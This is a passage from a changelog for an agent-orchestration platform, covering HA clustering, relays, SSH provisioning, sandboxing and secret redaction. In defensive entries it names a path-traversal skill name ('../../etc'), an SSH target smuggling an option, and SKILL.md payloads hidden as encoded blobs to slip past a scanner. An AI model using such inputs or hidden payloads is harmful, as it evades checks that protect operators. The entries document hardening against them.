  `--skip capabilities::tests --skip git::git_tests` ever since. All three
  probes now set `kill_on_drop(true)`; the whole suite runs unskipped,
  **230 passed in 53 s** (it was 174 with both modules excluded). Reproduced
  deterministically before the fix by running the two capability tests that
  spawn a process, in order: the first leaves `cmd --version` alive (`cmd`
  reads the flag as a command line, not a version query) and the second hangs
  with no child of its own. The mechanism inside `CreateProcess` was not
  diagnosed further; killing the child removes the precondition.

### Changed

- **`GET /v1/adapter-env` no longer returns the secret** (ADR 0028, phase 0).
  The list carried `value` verbatim, so the endpoint that exists to show *which*
  keys are configured was also the endpoint that hands them out. It now returns
  `fingerprint` (`sha256(value)[..8]`) and `value_len`, which answers "is the
  key I just pasted the stored one?" without answering anything else.
  - The route is **admin-only**. `operator_allowed` waved every `GET` through,
    so the view-only role could read the fleet's provider keys in one request;
    it now returns `403`, same as the write verbs.
  - `ag adapter-env ls` prints `fp=… len=…` instead of the value, and
    `ag adapter-env set` takes the value from stdin when the argument is
    omitted, so it stops landing in shell history and `ps`.
  - `ag adapter-env rm` now erases. A plain `DELETE` leaves the text in the
    page — measured on a live DB: still `grep`-able after `DELETE` and a WAL
    checkpoint, gone only after `VACUUM`. Removal is the only revocation verb
    the API has, so it now runs with `secure_delete` and truncates the WAL.
  - CP-pushed adapter env entries whose **name** looks like a secret
    (`*_KEY`, `*_TOKEN`, `*_SECRET`, `*_PASSWORD`, `*_PASS`, `*_PAT`) join the
    node's redactor list automatically. The control plane already knew they
    were keys; making the operator duplicate each one in `AGENTGRID_SECRETS`
    per node meant the key leaked unmasked on whichever node was forgotten.
    Values whose name is not a secret (`ANTHROPIC_BASE_URL`) are deliberately
    left readable — masking a URL would shred logs for nothing.
  - Breaking for any client that reads `value` from that endpoint. Nothing in
    the repo does: the web UI never calls it, and nodes receive the values in
    the poll response, not here.

## [0.7.0] - 2026-10-31

### Added

- **Install a node from the panel.** `Nodes → Install node…` provisions a
  remote host over ssh from the control plane: verify (or pin) the host key,
  copy `agentgrid-node-daemon`, write a `0600` env file with a one-shot
  enrollment token, start the daemon — with each step shown as it completes.
  - **Off by default.** `AGENTGRID_PROVISION_ENABLED=1` is required, because a
    control plane that can ssh into hosts is a different threat model from one
    that cannot (ADR 0027, threat model T35). Without the flag the API answers
    `403` naming the variable and the dialog renders that sentence plus the
    equivalent `ag nodes install` command — the panel is never a dead end.
  - **The credential is used, never kept.** A key path or password arrives in
    the request, lives for the install, is never stored, audited or logged
    (`InstallRequest` has no `Debug`); the attempt is audited as
    `node.install` before it runs.
  - **Jobs, not a blocking request.** `POST /v1/node-installs` answers `202`
    with a job id; `GET /v1/node-installs/{id}` and `/v1/node-installs` follow
    it. The install runs on `spawn_blocking` because it spawns `ssh`/`scp`.
  - **Direct transport only.** The CLI's default reverse tunnel points at the
    machine running the command — behind a button that is the CP itself — so
    the install requires a server URL the *node* can dial (the CP, or a peer's
    relay) and defaults to `AGENTGRID_PUBLIC_URL`.
  - `GET /v1/provisioning` reports whether installs are possible and why
    not (feature off, or no `agentgrid-node-daemon` next to the CP).
- **`crates/provision`** now owns the SSH provisioning that `ag nodes install`
  used to keep to itself, so the CLI and the control plane share one
  implementation of the security-sensitive part (host-key policy, argv
  construction, the `0600` env file).

- **A node can carry another node's traffic (`AGENTGRID_RELAY_LISTEN`).** When
  two hosts cannot talk directly but a third one reaches both — a node behind a
  firewall or a NAT, a replica across a segment that was never peered — the
  reachable node can now be the middle hop. `AGENTGRID_RELAY_LISTEN=0.0.0.0:7900`
  starts an HTTP/SSE/WS forwarder inside the daemon; the stranded peer sets
  `AGENTGRID_SERVER=http://that-node:7900` and nothing else. No second binary,
  no cluster token.
  - **No discovery, no token.** The standalone `agentgrid-cp-edge` finds the
    leader via `/v1/ha/status` with the cluster token, which a single-CP
    deployment does not have. A node does not need one: its transport already
    follows `X-AgentGrid-Leader` hints, so the relay forwards to `base()` — the
    control plane it would talk to right now — and follows a leader move on the
    next request.
  - **`poll`, `ws` and `auto` all survive the hop.** The forwarder proxies
    HTTP, streams SSE and artifacts, and bridges `/v1/node/ws`, so the client
    side needed no change. This is the gap the egress proxy pool (ADR 0012)
    could not close: `tokio-tungstenite` has no proxy support, so a proxied
    node silently fell back to polling.
  - **`AGENTGRID_RELAY_ALLOW=10.0.0.0/8,…`** bounds which peers may use it,
    checked against the connection address before any body is read. Empty means
    any source, and the daemon warns about it at startup — a relay widens who
    can reach the control plane. It does not bypass authentication: the peer's
    own `Authorization` is forwarded verbatim.
  - **Fail-loud:** an allowlist without a listen address, a relay pointed at
    itself, or a busy port stops the daemon at startup instead of leaving a
    relay that silently never ran.
  - **Redundancy is a list, not discovery.** `AGENTGRID_SERVERS=relay-a,relay-b`
    makes the node's existing endpoint rotation carry it onto the second hop
    when the first stops answering — nothing finds relay B on its own. Asserted
    end to end: `run-relay.sh` now starts two relays, kills the one the node is
    using, and requires the next pinned task to land through the other.
  - One hop only; chaining relays is not supported (ADR 0026).

### Changed

- `ag nodes install` (and the panel) now pass `-o ConnectTimeout=10` to every
  `ssh`/`scp`. Without it a host that never answers holds the caller for the
  kernel's TCP timeout, which behind a button reads as "the control plane hung".
- `ag nodes install` validates the SSH target before running anything: a
  leading `-` (which ssh would read as an option) or a control character is
  refused. IPv6 literals (`user@[::1]:2222`) keep working.

- **A `502`/`504` now rotates the node's endpoint — after three in a row.** A
  relay that is alive but has lost its own route to the control plane answers
  `502 control-plane unreachable`, and so does any egress proxy in front of a
  dead one. Neither is a transport error (the connection was established), so
  the connect/timeout rotation never saw them and the node sat on that endpoint
  forever while a working one sat unused in `AGENTGRID_SERVERS`. The counter is
  shared by `poll`, `heartbeat` and `ws`, cleared by any successful answer and
  by every endpoint change, and the threshold is three rather than one because a
  single bad gateway is a load balancer hiccup — moving the fleet on it is the
  reason this was not done earlier. `503` keeps its own meaning (standby, follow
  the leader hint); other `5xx`/`4xx` do not rotate. Enrollment retries the next
  endpoint on a gateway error instead of failing boot. Verified in-process
  against an endpoint that answers `502` (exactly three requests, then the loop
  works on the real control plane) and end to end: `run-relay.sh` now brings a
  relay back with an unreachable upstream, points the node at it, and requires
  the rotation on the third `502` plus a task through the working relay.

- **That threshold is a knob now: `AGENTGRID_GATEWAY_FAILURES_BEFORE_ROTATING`.**
  Three was a constant, and the ADR said why that was wrong — one fleet's "the
  relay lost its route" and another's "the load balancer hiccups every minute"
  want different numbers, and only the operator knows which. The default is
  unchanged, so a node that does not set the variable behaves exactly as before.
  Values below 2 are refused and fall back to the default *with a warning*: a
  single `502` is a blip, and a typo (`=1`, `=three`) must not silently turn
  into fleet-wide shuffling or a node that will not start. The constant keeps
  its compile-time `assert!` so the default itself cannot be edited to 1. Both
  rotation log lines printed the constant rather than the threshold in force —
  a node configured to rotate on 2 would have claimed "3 gateway errors in a
  row" — so they now read `endpoints.gateway_threshold()`. Covered by the
  parser/constructor/wiring unit tests plus the existing 502 loop test
  parameterised over the threshold; the threshold-2 case was verified red
  against the old code (`left: 3, right: 2`).

- **The web client's task body is typed, and a contract test keeps it honest.**
  `POST /v1/tasks` is hand-written in three places — `crates/common` is the
  schema, the two SDKs and `web/src/api.ts` are copies — and only the SDKs were
  checked against `docs/openapi.yaml`. The web copy took `body: unknown`, so a
  field the form forgot was a feature the UI simply could not reach while every
  task still succeeded: `retry_on_node_loss` reached the control plane and the
  CLI, and the form had it only because someone remembered. `CreateTaskInput`
  now mirrors the schema field for field, and the contract test parses it the
  same way it parses the SDKs — failing with the exact name of anything missing
  or invented. The form sends the node-loss field only when the box is
  unchecked, so an opt-out reaches the control plane as `false` while the
  default defers to it.

### Fixed

- **The gnu release tarball now starts on the distros it exists for.** v0.6.1's
  `x86_64-unknown-linux-gnu` asset was built natively on `ubuntu-latest` and
  linked that runner's glibc, so on Debian 12 (2.36) the control plane refused
  to start with `version 'GLIBC_2.38' not found` — the fallback was unusable
  on exactly the hosts that need a fallback. It now builds through `cross`, the
  same mechanism the musl targets already use, whose gnu image is Ubuntu 20.04
  based: the ceiling becomes **glibc 2.31**, and the build that shipped this
  change needed only **2.18** (measured by the gate on every binary), so Debian
  11/12/13 and Ubuntu 20.04+ are covered with room to spare. A new "glibc
  ceiling" step in `release.yml` reads the highest `GLIBC_x.y` each binary asks
  the loader for (`objdump -T`) and fails the build above 2.31, so this cannot
  drift back the next time `ubuntu-latest` moves. The release-notes block states
  the guarantee now instead of apologising for it.

- **The OpenAPI lint now fails on the two things it only warned about.**
  `redocly lint` exits 0 when its only complaints are warnings, and the
  `recommended` ruleset marks `no-unused-components` and
  `operation-4xx-response` as warnings — so a doc with an unused component, or
  an operation with no 4xx, printed "Woohoo! Your API description is valid."
  and passed the job. Both are `error` now, and both were checked against
  minimal documents that exited 0 before the change and 1 after; the real
  `docs/openapi.yaml` still passes. The other two classes the contract test
  cannot express were already errors in `recommended`:
  `path-parameters-defined` and `struct` (OpenAPI 3.0's `nullable:` under 3.1,
  where it is silently ignored).

- **The release page now says which tarball to download.** The
  `x86_64-unknown-linux-gnu` build *was* compiled on `ubuntu-latest` and linked
  that runner's glibc, so it needed 2.38+ — on Debian 12 (glibc 2.36)
  `agentgrid-control-plane` refused to start with `version 'GLIBC_2.38' not
  found`, verified on the v0.6.1 assets. (The build itself is fixed in the
  entry above; this is the documentation half.) The README called it a
  "fallback" and the release body said nothing, so the one artifact that cannot
  run on a common server was the one a reader would pick after musl failed for
  some other reason. `release.yml` prepends a "which binary should I download"
  block to every release body and the README states the requirement. (`ag`
  only prints `weak version 'GLIBC_2.39' not found` and keeps working — that
  symbol is weak, so the warning is not a failure.)

## [0.6.1] - 2026-10-30

### Added

- **`ag index` parses instead of guessing, and answers "where is this defined".**
  The old scanner detected symbols by line prefix and only at column 0, so on
  Rust it reported a file's types and free functions and *nothing inside an
  `impl` block* — the most common answer to "where is this defined" was
  missing, and the digest spliced into the attempt prompt
  (`AGENTGRID_REPO_INDEX=1`) described an API the code did not have. A new
  `agentgrid-index` crate parses with tree-sitter (rust, typescript/tsx,
  javascript, python, go, java, c, cpp) and reports every definition with its
  enclosing type or module.
  - **`ag index --find <name>`** answers the question directly, ranked exact →
    prefix → substring, so `SandboxKind::from_env` resolves even though the
    packet stores the container separately. A miss exits 1 (grep semantics, so
    it can gate a script).
  - A file that does not parse contributes no symbols rather than an error — a
    broken tree is the normal state of a repo an agent is mid-edit on.
  - Imports stay line-based: an import is a fixed leading keyword, so a parser
    buys nothing there. Cost is one parse per file (~1 s for this 226-file repo
    at `opt-level = "s"`), paid once per attempt and only when opted in.

- **`AGENTGRID_SANDBOX=bwrap` — an unprivileged namespace backend** (ADR 0022).
  Both existing backends have a prerequisite: `docker` needs a runtime, and a
  `systemd` scope needs a user manager plus root for `runuser`. A node with
  neither silently ran the agent as a plain child of the daemon, with the
  host's filesystem, pid space and network — the fallback was "no boundary at
  all". bubblewrap needs only unprivileged user namespaces, so
  `apt install bubblewrap` now buys a mount/pid/ipc/net boundary on a VPS, a CI
  runner or a dev box. The agent runs under `--unshare-all`, the host root is
  bind-mounted read-only with the worktree writable on top, `/tmp` is a tmpfs,
  and `--die-with-parent` means a hard daemon crash leaves nothing behind.
  - **Network is all-or-nothing:** `none` keeps the netns unshared,
    `unrestricted` shares it, `restricted` shares it **only** when an egress
    proxy URL is configured (the proxy is the filter) and then gets
    `HTTP(S)_PROXY` injected; an unknown task-supplied mode clamps to unshared.
  - **`AGENTGRID_RUN_AS_USER` must be numeric** (`1001:1001`) — `bwrap --uid`
    does not resolve names, so a named spec is refused at startup instead of
    being silently ignored.
  - **No cgroup limits** (`ResourceLimits` stays docker/systemd); the heartbeat
    reports `sandbox_backend = "bwrap"` with `enforced_limits = false` rather
    than over-claiming, and the RSS budget poll still bounds the attempt.
  - **Fail-closed startup:** the probe creates a real namespace, so a kernel
    with `unprivileged_userns_clone=0` (or a seccomp policy blocking `unshare`)
    stops the daemon at boot instead of failing every attempt.
  - The eval probe now keys its clean-env decision off
    `SandboxKind::inherits_daemon_env()` — a bwrap child runs on the host, so
    it must not inherit the daemon's secrets.
- **Attempts report where their time went.** The only timing that existed was
  `agentgrid_task_duration_seconds` over whole task durations, so "this attempt
  took 40 minutes" could not be decomposed. Each attempt now emits one `metric`
  event per phase — `workspace` (repo cache, worktree, upstream patches),
  `agent` (the adapter run, per feedback round), `validation` (the
  `validation_command`, per round) and `publish` (artifact upload + GitHub
  write-back) — carrying `{phase, ms}`. They are events rather than metrics, so
  they cost nothing per scrape and travel with the attempt:
  `ag tasks events <id> --json | jq 'select(.payload.phase)'`. `ms` is a
  duration, not an increment: the CP sums only `tokens`/`cost_cents`, so a
  phase can never inflate a budget. OTLP span export stays deferred (ADR 0025).
- **The approvals queue can show the task's diff inline.** A pending
  patch-review approval ("Review required") is decided on exactly the
  `changes.patch` text, and reading it meant leaving the queue for the task
  page — so approving a push could mean approving something that was never
  looked at. Each row now has a `Diff` toggle that fetches the patch on demand
  (one request per task, cached for the page's lifetime) and renders it
  read-only; when the artifact does not exist yet it says so and links to the
  task instead of showing an empty box. The renderer moved out of
  `TaskDetails.tsx` into `PatchView.tsx`, shared by both, with annotation
  click-through still only on the task page (where the rework flow lives).
- **`ag skills import` installs a pack of `SKILL.md` files.** Discovery already
  read `<root>/<name>/SKILL.md` and the control plane already had a trust
  ledger, but nothing in between turned a directory of skills (a repo checkout,
  a published pack) into that layout — onboarding meant copying directories by
  hand and hoping the frontmatter was right. Three properties matter more than
  convenience here:
  - **the scanner gates the import**: a skill with a `Critical` finding is
    refused and the findings are printed; `--force` is the explicit override,
    and skills are instructions an agent follows, so "install first, review
    later" is the wrong default;
  - **the name cannot escape the destination**: it comes from the imported
    file's own frontmatter (untrusted input), so it is restricted to
    `[A-Za-z0-9._-]` — `../../etc` is refused, not joined;
  - **re-running is idempotent**: unchanged content writes nothing and reports
    `unchanged`, changed content reports `replaced`, so a provisioning script
    can run it every boot.
  Local-only (no control plane): the node discovers the installed skills on its
  next attempt and the trust ledger still decides whether they activate.
- **The skill scanner sees through encoded payloads** (ADR 0024).
  `scan_content` was a regex catalog over the literal text, so a `SKILL.md`
  that shipped its payload as a bare base64/hex/percent blob produced "no
  findings" — while the agent, or any tool the skill drives, decoded it at run
  time. The scanner now decodes every encoded-looking run and runs the same
  catalog over the decoded text, reporting `<pattern>_encoded` at the offset of
  the blob in the original document (a reviewer is pointed at something they
  can find in the file). Bounded on purpose, since this runs on the
  registration path: ≥ 24-byte runs, ≤ 64 KiB per blob, ≤ 32 blobs, 2 layers,
  and decoded bytes must read as text — a benign encoded example still reports
  nothing.

- **`ag eval` measures an agent change instead of describing it.** `evals.rs`
  is a self-healing *validation* loop (pinned commands, tamper-checked) and
  produced no score, so "did this change make the agent worse, or just
  different?" had no answer. A fixture of cases now runs as ordinary tasks —
  same `POST /v1/tasks`, so retries, budgets and validation feedback apply
  unchanged — and reports pass rate, tokens and cost.
  - **A case is a task:** the score cannot be better than production because
    the harness took a shortcut.
  - **`adapter` is required** (fixture level, per-case override). Defaulting it
    to `mock` would report a pass rate for a run that never happened.
  - **Tokens and cost are the budget's own numbers** — summed from the
    per-event `metric` increments, paged by `ingest_id` so a chatty attempt is
    not truncated at one page and under-billed on exactly the runs that cost
    the most.
  - **`--baseline` diffs a previous run:** a lost pass, a case dropped from the
    fixture (the cheapest way to "improve" a pass rate) and a cost rise above
    25 % are each a non-zero exit. `--json` prints one document that doubles as
    the next `--baseline`, and progress goes to stderr so stdout stays
    parseable.
  - `expect: "fail"` pins a known limitation, so a fixture records it instead
    of quietly dropping the case. Covered by `tests/e2e/run-eval.sh`
    (two mock cases, exact token/cost assertions, a self-baseline and a lost
    pass).

- **Sessions in git — the attempt transcript now travels with its commit.**
  The event stream lives in the control-plane DB, which is the right place for
  the full log and the wrong place to look while reading a diff: "why did this
  line change" is asked *at the commit*. `AGENTGRID_NOTES=off|local|push`
  (default `off`) attaches a git note to the commit the attempt produced — the
  prompt, the adapter, the exit status, the validation verdict, a budget
  breach, and a pointer to the full transcript.
  - Notes go to **`refs/notes/agentgrid`**, not `refs/notes/commits`, so a
    user's own notes are never touched. Read with
    `git notes --ref=agentgrid show <sha>`.
  - **The note is authored by `agentgrid <agentgrid@agentgrid>`, explicitly.**
    Writing a note creates a commit, so git needs an identity — and a fresh
    node (or CI) has no global `user.name`, which failed every note with
    "Author identity unknown" on any host where nobody had run `git config`.
  - **The note contains the prompt**, which is whatever an operator typed.
    Hence the default, and why `push` needs two opt-ins: `push` mode *and* a
    task that already has `github_push`. An unrecognised value is read as
    `off` — a typo must not start publishing prompts.
  - **A note does not keep its commit reachable** (`git fsck` still reports an
    unpushed commit as unreachable while the note exists). The sha is repeated
    inside the note so it stays readable after the object is pruned.
  - **A local note is protected from the node's own fetches.** The repository
    mirror is a `--mirror` clone, so its fetch refspec is `+refs/*:refs/*` and
    the fetch runs `--prune`; a note written in `local` mode exists only on that
    node, so the *next* attempt on the same repository deleted it (verified on a
    scratch mirror: one note before `fetch --prune`, zero after — the feature
    would have looked right in a one-shot test and lost every note in
    production). Writing a note adds `^refs/notes/agentgrid` to
    `remote.origin.fetch`, which carves the ref out of the fetch and protects
    it from the prune.
  - **Never fails an attempt.** Every outcome is a `session_note` /
    `session_note_failed` log event, and a non-fast-forward push — the expected
    result when another node noted the same commit first — is a log line.
  - `github::push_branch` was split into `push_branch` + `push_ref` so a
    non-branch refspec uses the same askpass path (token in a 0600 helper, not
    in `git`'s argv).
  - Covered end to end by `tests/e2e/run-notes.sh` (a real `file://` remote, a
    real attempt, `git notes` in the node's mirror, and a second attempt with
    the variable unset proving the default).

- **OTLP trace export (backlog 6b, `--features opentelemetry`).** ADR 0025
  deferred this because there was no collector to verify against, and
  "unverified telemetry is worse than none". The objection was to *unverified*,
  not to the exporter — so the verification came first and the feature followed.
  With `OTEL_EXPORTER_OTLP_ENDPOINT` set, the control plane ships spans to a
  collector; unset, nothing is built, nothing runs, and the default binary keeps
  its dependency graph.
  - **`main` now composes a `Registry`** (`registry().with(env_filter)
    .with(fmt_layer).with(otel_layer)`) instead of `fmt().init()`, which installs
    a subscriber nothing can be added to. The otel layer is an `Option`, so the
    unconfigured path is free.
  - **`shutdown()` is called on the way out of `main`** — dropping the provider
    discards queued spans, which would make export look like it works most of
    the time.
  - The exporter is HTTP/protobuf over the **blocking** reqwest client: the
    batch processor flushes from its own thread, outside the tokio runtime.
  - **Verified without a collector:**
    `otel::tests::a_span_reaches_an_otlp_endpoint` starts a one-shot HTTP
    receiver on a loopback port, emits a span, flushes, and asserts a non-empty
    protobuf body arrived on `/v1/traces`. It caught two bugs before a
    deployment did — `with_endpoint` takes the URL verbatim (so the base URL
    posted to `/`, a 404 from any collector), and the async client had no
    runtime on the batch thread.
  - CI now runs `clippy --features opentelemetry` plus that test: the feature is
    opt-in, and before this nothing in CI compiled it at all.

### Changed

- **The index packet's symbols are richer and the digest is capped per file.**
  `files[].symbols[]` gains `container` (the enclosing type or module) and its
  `kind` values become the language-neutral names (`function`, `method`,
  `struct`, `class`, `interface`, …) instead of the coarse `fn` / `type`. A
  method is now `method`, not `function`, so a reader can tell whether it is
  callable on its own. The digest spliced above the profile text also caps names
  per file (12, files stay at 20) and counts what it elided as `(+N more)`:
  with methods indexed one large module would otherwise spend the whole digest,
  which is a token cost on every attempt. Consumers that only read symbol names
  — the digest injector — are unaffected.

- **A failed build no longer publishes the node-daemon image.** `node-image`
  had no `needs: build`, so it pushed `:vX.Y.Z`, `:X.Y` and `:latest` to GHCR
  whether or not the binaries built — `docker pull ...:latest` could hand out a
  node daemon from a release that never shipped. It now depends on `build`,
  like the GitHub Release job already did.
- **The release workflow refuses a tag that disagrees with the crate version.**
  A `v9.9.9` tag on a `0.6.0` tree used to publish happily: the binaries report
  `0.6.0`, the release is named `9.9.9`, and the GHCR image goes out as `:9.9.9`
  and `:latest` — three different answers to "what is this?". The `build` job
  now compares `${GITHUB_REF_NAME#v}` with `[workspace.package] version` before
  anything is compiled, and fails with both values in the message.
  `cargo test --workspace` already covers the other three pins (`info.version`,
  both SDK package versions) through `contract.rs`, so the tag only has to
  agree with the crate. A pre-release tag therefore needs the crate version to
  carry the same suffix (`0.6.0-rc1`) — the tag is the claim, the tree is the
  evidence.

### Fixed

- **The cluster-executor capability probe is bounded, like the simple one.**
  `probe_cluster_adapter` ran the executor's `--version` with no timeout, so a
  wedged binary stalled the sequential heartbeat loop — the exact failure Audit
  X-B10 fixed for `probe_adapter`, which is why the two now look alike. On a
  Windows dev host the unbounded call made the node-daemon suite sit on
  `capabilities::tests` for over a minute per test.

## [0.6.0] - 2026-10-30

### Added

- **A lost attempt can be retried automatically, on a different node.** A node
  that disappears mid-run is the one failure the control plane has no evidence
  about: the attempt ends `lost`, no completion report ever arrives, and
  nothing is known about what the agent already did. That used to be terminal
  (`failed` / `node_lost`) even with `max_attempts` budget left, because the
  auto-retry for reported failures lives in `complete_attempt` — which a dead
  node never calls. The two paths now agree: `lose_node_attempts` spends the
  same `max_attempts` budget, puts the task back in `queued`, and writes an
  audit row (`task.retry.auto`) naming the node and the lost attempt.

  The retry is steered onto a **different** node. `avoid_node_id` is set when
  an attempt is lost and cleared when the next attempt is assigned, and the
  scheduler skips that node — otherwise "retry" would mean the same node
  getting another go at the work that just killed it. Avoidance is a
  preference, not a lock: when the avoided node is the only one online the skip
  is lifted, because retrying there beats parking the task in `queued` forever.
  `GET /v1/tasks/{id}/eligibility` reports the skipped node with that reason, so
  a task held back by avoidance does not read like a scheduler bug.

  Repeating side effects is a product decision, not a technical one — the lost
  attempt may already have pushed a branch or called out to the world — so it
  is per task: `retry_on_node_loss` (default `true`) and
  `--no-retry-on-node-loss` on the CLI. A default task (`max_attempts = 1`) is
  unaffected either way: there is no budget to spend.
- **ACP `usage_update` now feeds both budget ceilings.** Native ACP agents
  report usage as running session totals
  (`{ used, size, cost: { amount, currency } }`), and the budget path never saw
  them: only the wrapper adapters (`claude`, `codex`) emitted `progress` events
  with per-event deltas, so a native ACP agent stayed at zero spend and zero
  tokens no matter what it cost. `map_session_update` now maps `usage_update`
  onto `EventKind::Usage` and normalizes both numbers:

  * `cost.amount` (USD) → integer `cost_cents` flagged `cost_cumulative`.
    `EventSink` converts it to a per-event delta before accumulating, because
    summing a cumulative value inflates spend quadratically (5 + 12 + 20 = 37¢
    for a 20¢ session) and trips ceilings that never fired. `saturating_sub`
    keeps an account-rotation reset from subtracting out of the running total.
  * `used` (context-window occupancy) → `tokens` flagged `tokens_gauge`. It is
    a gauge, not a counter: it rises as the conversation grows and falls when
    the agent compacts, so the node counts only positive movement. That makes
    the token total monotone — a compaction lowers the baseline instead of
    refunding budget, and the same tokens are never counted twice when the
    context refills. `max_tokens` therefore now works on the ACP path, as a
    proxy for consumption rather than an exact count.

  The node also rewrites the event it stores so `tokens`/`cost_cents` hold the
  **increment**, keeping the raw readings under `used`/`cost_cumulative_cents`.
  The control plane aggregates these events with a plain
  `SUM(json_extract(payload, '$.tokens'))`, so a running total left in place
  would be summed across updates and inflate the workflow budget — a latent
  bug for `cost_cents` as well, fixed by the same rewrite.

  Non-USD currencies are left unconverted (no FX table here; passing EUR off as
  USD would be wrong by a factor) and the original `cost` object stays in the
  payload for inspection.
- **HA chaos is a CI gate.** `.github/workflows/ha-chaos.yml` builds the
  cluster binaries and runs the process-based scenarios (`run-ha-3host.sh`,
  `run-ha-2pluswitness.sh`, `run-ha-partition.sh`, `run-ha-incremental.sh`)
  as a 4-way matrix on ubuntu-latest: on every push touching
  `crates/control-plane/src/ha/`, `crates/edge/`, `crates/node-daemon/src/`
  or `tests/e2e/run-ha-*.sh`, nightly at 04:00, and on PRs labelled
  `ha-chaos`. Per-scenario logs are uploaded even on success
  (`AG_E2E_KEEP=1`). Until now the only tests that kill a leader and assert
  "exactly one leader / no acknowledged write lost" ran by hand.
- **HA observability: metrics, dashboard row, alert rules.** `/metrics` now
  emits `agentgrid_cp_term`, `agentgrid_cp_applied_seq`,
  `agentgrid_cp_snapshot_seq`, `agentgrid_cp_snapshot_age_seconds`,
  `agentgrid_cp_has_leader`, `agentgrid_cp_leader_contact_age_seconds`,
  `agentgrid_cp_need_full_snapshot`,
  `agentgrid_cp_changeset_batches_applied_total` and
  `agentgrid_cp_changeset_apply_failures_total` (HA mode only, so single-mode
  output is unchanged). `deploy/grafana/agentgrid.json` gained an
  "HA cluster (ADR 0021)" row, and `docs/monitoring.md` documents the metrics
  plus six alert rules (leaderless, dual leaders, replication stalled,
  snapshot stale, changeset failures, edge leaderless).
- **`AGENTGRID_HA_CHANGESET_RETENTION`** (default 256, `0` disables): the
  leader now prunes object-storage changeset batches that its newest snapshot
  already contains. See "Fixed" below for why the bucket could not stay
  bounded before.
- **Edge forwarder unit tests.** `crates/edge` had 423 lines and zero tests;
  it now covers leader discovery across upstreams, leaderless `503` +
  `Retry-After`, the single-retry budget after `503 not_leader`, hop-by-hop
  header stripping, the `/metrics` counters, and — against an upstream that
  accepts the connection and never answers — a bounded timeout that fails
  over instead of hanging.

- **Control-plane HA phase 6: stable endpoint, deploy, ADR, chaos.** Stateless
  edge forwarder `crates/edge` (binary `agentgrid-cp-edge`) discovers the
  leader via `GET /v1/ha/status`, forwards HTTP/SSE/downloads unchanged,
  retries once after `503 not_leader` or connect error, bridges the node
  WebSocket, answers `503` + `Retry-After` when leaderless, and exposes
  Prometheus text metrics at `/metrics`. Dockerfile `Dockerfile.edge` +
  release workflow build/size/smoke/checksum/upload entries. Compose files
  `deploy/compose/ha-3data.yml` (3 data hosts + edge) and
  `ha-2pluswitness.yml` (2 data + witness + edge), plaintext dev variants;
  `deploy/install-control-plane.sh` gained HA flags
  (`--ha-role/--ha-node-id/--ha-cluster-id/--ha-cluster-token/--ha-peers/
  --ha-witnesses/--ha-advertise-url/--ha-rpo-mode/--ha-snapshot-interval/
  --ha-allow-plaintext`). Chaos e2e:
  `tests/e2e/run-ha-3host.sh`, `run-ha-2pluswitness.sh`,
  `run-ha-partition.sh` (kill/SIGSTOP leader, assert exactly one leader, edge
  forwarding, post-failover task, no dual writers). Docs: ADR 0021
  (`docs/decisions/0021-control-plane-high-availability.md`, supersedes ADR
  0001 constraint #9 and ADR 0008 deferral, keeps no-active-active and no-NFS),
  `docs/ha-runbook.md`, `docs/ha-deployment.md`, threat-model additions
  (T28–T34), monitoring via existing `/metrics` + Grafana dashboard.** Optional `AGENTGRID_HA_MODE=ha` runs the
  control plane as an active-passive cluster (`data` leaders/standbys plus
  token-only `witness` voters) with term/epoch election, quorum leases that
  fence stale leaders, `VACUUM INTO` snapshot replication verified by SHA-256
  and `quick_check`, and a standby that answers only `/health/*` and
  `/v1/ha/*` until promoted. Single mode is byte-for-byte the old path.
  Operator surface: `ag cluster status|promote|demote|snapshot`; e2e:
  `tests/e2e/run-ha-manual.sh`.
- **Control-plane HA phase 3: automated failover, artifact and client
  failover.** Candidates only campaign when the old leader is unreachable and
  refuse promotion when any voter is ahead; catch-up is bounded by
  `AGENTGRID_HA_APPLY_TIMEOUT_SECS`. Artifact bytes replicate separately from
  snapshots: the leader eagerly pushes the stored file (SHA-256 of the bytes
  on disk, `.zst` aware) to peers, and a promoted leader pulls + verifies a
  missing blob on read (`artifacts.stored_sha256`, migration 0094).
  `node-daemon` accepts `AGENTGRID_SERVERS` (ordered CP URLs), follows the
  `x-agentgrid-leader` hint on 503, reconnects immediately on WS close `4004`,
  and retries enrollment across replicas; the CLI probes `AGENTGRID_SERVERS`
  at startup; TS/Python SDKs take an ordered URL list. e2e:
  `tests/e2e/run-ha-failover.sh` (`kill -9` leader, measured RTO ~2s, in-flight
  task survives, artifact pulled from a peer, node follows, rejoin as
  standby, graceful demote closes WS `4004`).
- **Control-plane HA phase 4: incremental changeset replication.**
  `AGENTGRID_HA_RPO_MODE=async|sync` (build feature `ha-incremental`) records
  every write transaction with the SQLite session extension and ships
  changesets to the data replicas instead of waiting for snapshots. `async`
  coalesces commits into ≤1s batches and demotes the leader when no data
  replica acknowledges within `AGENTGRID_HA_ASYNC_MAX_LAG_MS`; `sync` holds
  the write gate across a data-quorum ack, so an acknowledged write survives
  leader loss (RPO=0). Standbys apply batches atomically with
  `synchronous=FULL`, reject gaps/schema mismatches/conflicts (leader falls
  back to a snapshot), and a demoted leader refuses increments until a forced
  snapshot restores it. The session extension is compiled in via
  `.cargo/config.toml` (no bindgen/libclang); writes that bypassed the fence
  now go through `Store::write_one`. e2e:
  `tests/e2e/run-ha-incremental.sh` (async/sync, no snapshots cut, `kill -9`
  leader keeps the acknowledged task).
- **The web UI can opt out of node-loss retry.** The new-task form had no way
  to set `retry_on_node_loss`, so the policy shipped below was CLI- and
  API-only: an operator who wanted a loss to stay terminal had to leave the UI.
  It is now a checkbox in the Advanced section (on by default, mirroring the
  server default) next to `Max attempts`, which it needs to be above 1 to
  matter — a loss spends one attempt of that budget.
- **`redocly lint` runs in CI, so the OpenAPI document cannot rot again.**
  `docs/openapi.yaml` is the contract with the hand-written TS client, and the
  Rust contract test covers syntax, `$ref`s, security-scheme names and DTO
  parity — but it cannot express the style rules that were quietly broken:
  58 operations that never declared the path parameters their own template
  requires, 52 `nullable: true` keywords OpenAPI 3.1 ignores, an unused
  component, an operation documenting no 4xx. The new `openapi` job in
  `ci.yml` runs the pinned CLI (2.72.1) with `redocly.yaml`, where the only
  rule turned off is `operation-operationId` (the client addresses routes by
  path, so ids would be identifiers nobody reads). With it off the document
  reports **zero** problems, so any new one fails the job.

- **Both SDKs expose the whole `CreateTaskRequest`, not a hand-picked
  subset.** `run()` accepted 7 of the 26 fields, so `max_attempts`, both budget
  ceilings, `retry_on_node_loss`, the consensus tags and the GitHub write-back
  options were unreachable from Python and TypeScript — a feature gap with no
  error attached to it. `run()` now takes every field the API takes, and unset
